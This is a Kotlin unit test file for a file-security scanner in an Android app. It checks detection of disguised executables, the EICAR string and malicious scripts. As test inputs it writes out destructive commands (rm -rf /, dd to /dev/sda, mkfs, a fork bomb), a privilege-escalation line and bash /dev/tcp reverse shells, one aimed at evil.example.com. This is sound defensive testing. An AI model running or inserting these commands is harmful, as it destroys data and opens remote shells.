package com.lianglliu.filewise.core.domain.security

import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test

class FileSecurityScannerTest {

    private val scanner = FileSecurityScanner()

    @Test
    fun safeNormalText_isSafe() {
        val text = "{\n  \"name\": \"FileWise\",\n  \"offline\": true\n}"
        val result = scanner.scan(
            headerBytes = text.toByteArray(Charsets.UTF_8),
            textSample = text,
            fileName = "config.json"
        )
        assertEquals(SecurityScanResult.Safe, result)
    }

    @Test
    fun safeShellScript_isSafe() {
        val script = """
            #!/bin/bash
            echo "Starting build..."
            rm -rf build/
            mkdir -p dist/
            echo "Done"
        """.trimIndent()

        val result = scanner.scan(
            headerBytes = script.toByteArray(Charsets.UTF_8),
            textSample = script,
            fileName = "build.sh"
        )
        assertEquals(SecurityScanResult.Safe, result)
    }

    @Test
    fun disguisedElfBinary_detectedAsThreat() {
        // \x7fELF header disguised as readme.txt
        val elfHeader = byteArrayOf(0x7F, 0x45, 0x4C, 0x46, 0x02, 0x01, 0x01, 0x00)
        val result = scanner.scan(
            headerBytes = elfHeader,
            textSample = null,
            fileName = "malicious_script.txt"
        )
        assertTrue(result is SecurityScanResult.ThreatDetected)
        val threat = result as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCategory.DISGUISED_EXECUTABLE, threat.category)
        assertTrue(threat.isDisguisedBinary)
        assertTrue(threat.threatName.contains("ELF"))
    }

    @Test
    fun disguisedDexBytecode_detectedAsThreat() {
        val dexHeader = "dex\n035\u0000".toByteArray(Charsets.US_ASCII)
        val result = scanner.scan(
            headerBytes = dexHeader,
            textSample = null,
            fileName = "notes.txt"
        )
        assertTrue(result is SecurityScanResult.ThreatDetected)
        val threat = result as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCategory.DISGUISED_EXECUTABLE, threat.category)
        assertTrue(threat.threatName.contains("DEX"))
    }

    @Test
    fun disguisedWindowsPe_detectedAsThreat() {
        val peHeader = ByteArray(128)
        peHeader[0] = 0x4D // 'M'
        peHeader[1] = 0x5A // 'Z'
        // offset 0x3C points to offset 64
        peHeader[0x3C] = 64
        // At offset 64, write PE\0\0
        peHeader[64] = 0x50 // 'P'
        peHeader[65] = 0x45 // 'E'
        peHeader[66] = 0x00
        peHeader[67] = 0x00

        val result = scanner.scan(
            headerBytes = peHeader,
            textSample = null,
            fileName = "invoice.txt"
        )
        assertTrue(result is SecurityScanResult.ThreatDetected)
        val threat = result as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCategory.DISGUISED_EXECUTABLE, threat.category)
        assertTrue(threat.threatName.contains("PE"))
    }

    @Test
    fun disguisedMachOBinary_detectedAsThreat() {
        val machoHeader = byteArrayOf(0xFE.toByte(), 0xED.toByte(), 0xFA.toByte(), 0xCF.toByte())
        val result = scanner.scan(
            headerBytes = machoHeader,
            textSample = null,
            fileName = "output.log"
        )
        assertTrue(result is SecurityScanResult.ThreatDetected)
        val threat = result as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCategory.DISGUISED_EXECUTABLE, threat.category)
        assertTrue(threat.threatName.contains("Mach-O"))
    }

    @Test
    fun disguisedJavaClass_detectedAsThreat() {
        val classHeader = byteArrayOf(0xCA.toByte(), 0xFE.toByte(), 0xBA.toByte(), 0xBE.toByte(), 0x00, 0x00, 0x00, 0x34)
        val result = scanner.scan(
            headerBytes = classHeader,
            textSample = null,
            fileName = "Main.txt"
        )
        assertTrue(result is SecurityScanResult.ThreatDetected)
        val threat = result as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCategory.DISGUISED_EXECUTABLE, threat.category)
        assertTrue(threat.threatName.contains("Java"))
    }

    @Test
    fun disguisedZipOrApk_detectedAsThreat() {
        val zipHeader = byteArrayOf(0x50, 0x4B, 0x03, 0x04, 0x14, 0x00, 0x00, 0x00)
        val result = scanner.scan(
            headerBytes = zipHeader,
            textSample = null,
            fileName = "data.json"
        )
        assertTrue(result is SecurityScanResult.ThreatDetected)
        val threat = result as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCategory.DISGUISED_EXECUTABLE, threat.category)
        assertTrue(threat.threatName.contains("APK") || threat.threatName.contains("Archive"))
    }

    @Test
    fun eicarTestVirusSignature_detectedAsThreat() {
        val eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}\$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!\$H+H*"
        val result = scanner.scanContent(eicar)
        assertTrue(result is SecurityScanResult.ThreatDetected)
        val threat = result as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCategory.VIRUS_SIGNATURE, threat.category)
        assertEquals("EICAR-Standard-AV-Test", threat.threatName)
    }

    @Test
    fun destructiveRootWipeCommand_detectedAsThreat() {
        val dangerousScript = "#!/bin/sh\nrm -rf / --no-preserve-root\n"
        val result = scanner.scanContent(dangerousScript)
        assertTrue(result is SecurityScanResult.ThreatDetected)
        val threat = result as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCategory.MALICIOUS_SCRIPT, threat.category)
        assertTrue(threat.threatName.contains("Wipe"))
    }

    @Test
    fun destructiveDiskWipeCommand_detectedAsThreat() {
        val dangerousScript = "dd if=/dev/zero of=/dev/sda bs=1M"
        val result = scanner.scanContent(dangerousScript)
        assertTrue(result is SecurityScanResult.ThreatDetected)
        val threat = result as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCategory.MALICIOUS_SCRIPT, threat.category)
        assertTrue(threat.threatName.contains("Disk"))
    }

    @Test
    fun destructivePartitionFormatCommand_detectedAsThreat() {
        val dangerousScript = "mkfs.ext4 /dev/nvme0n1"
        val result = scanner.scanContent(dangerousScript)
        assertTrue(result is SecurityScanResult.ThreatDetected)
        val threat = result as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCategory.MALICIOUS_SCRIPT, threat.category)
        assertTrue(threat.threatName.contains("Format"))
    }

    @Test
    fun forkBomb_detectedAsThreat() {
        val forkBomb = ":(){ :|:& };:"
        val result = scanner.scanContent(forkBomb)
        assertTrue(result is SecurityScanResult.ThreatDetected)
        val threat = result as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCategory.MALICIOUS_SCRIPT, threat.category)
        assertTrue(threat.threatName.contains("Fork Bomb"))
    }

    @Test
    fun reverseShell_detectedAsThreat() {
        val reverseShell = "bash -i >& /dev/tcp/192.168.1.100/4444 0>&1"
        val result = scanner.scanContent(reverseShell)
        assertTrue(result is SecurityScanResult.ThreatDetected)
        val threat = result as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCategory.MALICIOUS_SCRIPT, threat.category)
        assertTrue(threat.threatName.contains("Reverse Shell"))
    }

    @Test
    fun androidRootTampering_detectedAsThreat() {
        val script = "su -c 'chmod 777 /data/local/tmp/exploit'"
        val result = scanner.scanContent(script)
        assertTrue(result is SecurityScanResult.ThreatDetected)
        val threat = result as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCategory.MALICIOUS_SCRIPT, threat.category)
        assertTrue(threat.threatName.contains("Privilege Escalation"))
    }

    @Test
    fun binarySmugglingNullBytes_detectedAsThreat() {
        val smuggledBytes = "Hello World".toByteArray(Charsets.UTF_8).toMutableList().apply {
            add(0x00)
            addAll("Some injected binary code".toByteArray(Charsets.UTF_8).toList())
        }.toByteArray()

        val result = scanner.scan(
            headerBytes = smuggledBytes,
            textSample = null,
            fileName = "report.txt"
        )
        assertTrue(result is SecurityScanResult.ThreatDetected)
        val threat = result as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCategory.BINARY_SMUGGLING, threat.category)
        assertEquals(ThreatCode.NULL_BYTE_SMUGGLING, threat.threatCode)
    }

    @Test
    fun legitimateBinaryExtensions_areNotFalseFlaggedAsDisguised() {
        val elf = byteArrayOf(0x7F, 0x45, 0x4C, 0x46, 0x02, 0x01, 0x01, 0x00)
        assertEquals(SecurityScanResult.Safe, scanner.scan(elf, null, "libnative.so"))
        val dex = "dex\n035\u0000".toByteArray(Charsets.US_ASCII)
        assertEquals(SecurityScanResult.Safe, scanner.scan(dex, null, "classes.dex"))
        val javaClass = byteArrayOf(0xCA.toByte(), 0xFE.toByte(), 0xBA.toByte(), 0xBE.toByte(), 0x00, 0x00, 0x00, 0x34)
        assertEquals(SecurityScanResult.Safe, scanner.scan(javaClass, null, "Main.class"))
    }

    @Test
    fun bomlessUtf16TextAndAnsiLog_areSafe() {
        val utf16 = "Hello FileWise UTF-16 without BOM\nLine 2\n".toByteArray(Charsets.UTF_16LE)
        assertEquals(SecurityScanResult.Safe, scanner.scan(utf16, null, "notes.txt"))

        val ansiLog = "\u001B[32mINFO\u001B[0m Build succeeded\n\u001B[31mWARN\u001B[0m Minor\n"
        assertEquals(SecurityScanResult.Safe, scanner.scan(ansiLog.toByteArray(), ansiLog, "build.log"))
    }

    @Test
    fun benignCommandsAndDocs_doNotTriggerFalsePositives() {
        // dd writing to /dev/null is benign benchmark
        assertEquals(SecurityScanResult.Safe, scanner.scanContent("dd if=/dev/zero of=/dev/null bs=1M count=10"))
        // rm -f * without -r or root path
        assertEquals(SecurityScanResult.Safe, scanner.scanContent("rm -f *.tmp"))
        // "sync" must not match word-bounded "nc"
        assertEquals(SecurityScanResult.Safe, scanner.scanContent("sync foo -e /bin/sh"))
        // Docs merely mentioning EICAR name without full signature
        assertEquals(SecurityScanResult.Safe, scanner.scanContent("We test antivirus with EICAR-STANDARD-ANTIVIRUS-TEST-FILE docs."))
    }

    @Test
    fun hardenedMaliciousPatterns_detectedWithThreatCodeAndNeutralEnglishDescription() {
        val rootGlob = scanner.scanContent("rm -rf /*")
        assertTrue(rootGlob is SecurityScanResult.ThreatDetected)
        val wipeThreat = rootGlob as SecurityScanResult.ThreatDetected
        assertEquals(ThreatCode.DESTRUCTIVE_WIPE, wipeThreat.threatCode)
        assertTrue("Description must not contain hardcoded Chinese: ${wipeThreat.description}",
            wipeThreat.description.none { it in '\u4E00'..'\u9FFF' })

        val hostnameRevShell = scanner.scanContent("bash -i >& /dev/tcp/evil.example.com/4444 0>&1")
        assertTrue(hostnameRevShell is SecurityScanResult.ThreatDetected)
        assertEquals(ThreatCode.REVERSE_SHELL_TCP, (hostnameRevShell as SecurityScanResult.ThreatDetected).threatCode)
    }
}
